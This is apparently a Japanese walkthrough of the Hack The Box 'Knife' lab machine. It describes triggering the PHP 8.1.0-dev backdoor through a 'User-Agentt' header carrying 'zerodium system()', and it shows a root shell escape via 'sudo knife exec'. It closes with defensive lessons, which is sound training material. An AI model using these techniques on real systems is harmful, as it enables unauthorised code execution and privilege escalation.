# Knife

| | |
|---|---|
| OS | Linux (Ubuntu) |
| Difficulty | Easy |
| 攻略日 | 2022-01-14 |
| 主要テクニック | PHP 8.1.0-dev バックドア (User-Agentt RCE) / sudo knife による権限昇格 |

## Recon

nmap で 22, 80。Web は「Emergent Medical Idea (EMA)」。

![](../img/Knife_01.png)

レスポンスヘッダに `X-Powered-By: PHP/8.1.0-dev` が出る。

## Foothold

### PHP 8.1.0-dev バックドア (User-Agentt RCE)

PHP 8.1.0-dev のソースには、`User-Agentt` ヘッダに `zerodium system('<cmd>');` を渡すと任意コードが実行されるバックドアが混入していた時期がある。searchsploit に PoC (49933.py) がある。

![](../img/Knife_06.png)

PoC を実行すると james ユーザとしてコマンド実行できる。

![](../img/Knife_09.png)

user.txt を取得。

> 補足: `X-Powered-By` でマイナーな `-dev` ビルドが見えたらサプライチェーン混入を疑う。PHP 8.1.0-dev の `User-Agentt`（tが2つ）はソースに仕込まれたバックドア。

## Privilege Escalation

### sudo knife → root

```
$ sudo -l
User james may run the following commands on knife:
    (root) NOPASSWD: /usr/bin/knife
```

knife は Chef の CLI で、`exec` に Ruby を渡して実行できる。root で動くので任意コマンドが root 権限で走る。

```
$ sudo knife exec -E 'exec "/bin/sh"'
# id
uid=0(root)
```

> 補足: `sudo -l` で root 実行できるツールが Ruby/Python を内包していれば、そのスクリプト実行機能でシェルを起動できる（GTFOBins の knife も同様）。

## Lessons Learned

- `X-Powered-By` 等のバージョン表記は要チェック。`-dev` ビルドはバックドア混入事例があり、PHP 8.1.0-dev の `User-Agentt` RCE は代表例。
- `sudo -l` で許可されたツールがスクリプト実行機能を持つなら、そこからシェルエスケープで root になれる。knife/ruby/python などは GTFOBins で確認。
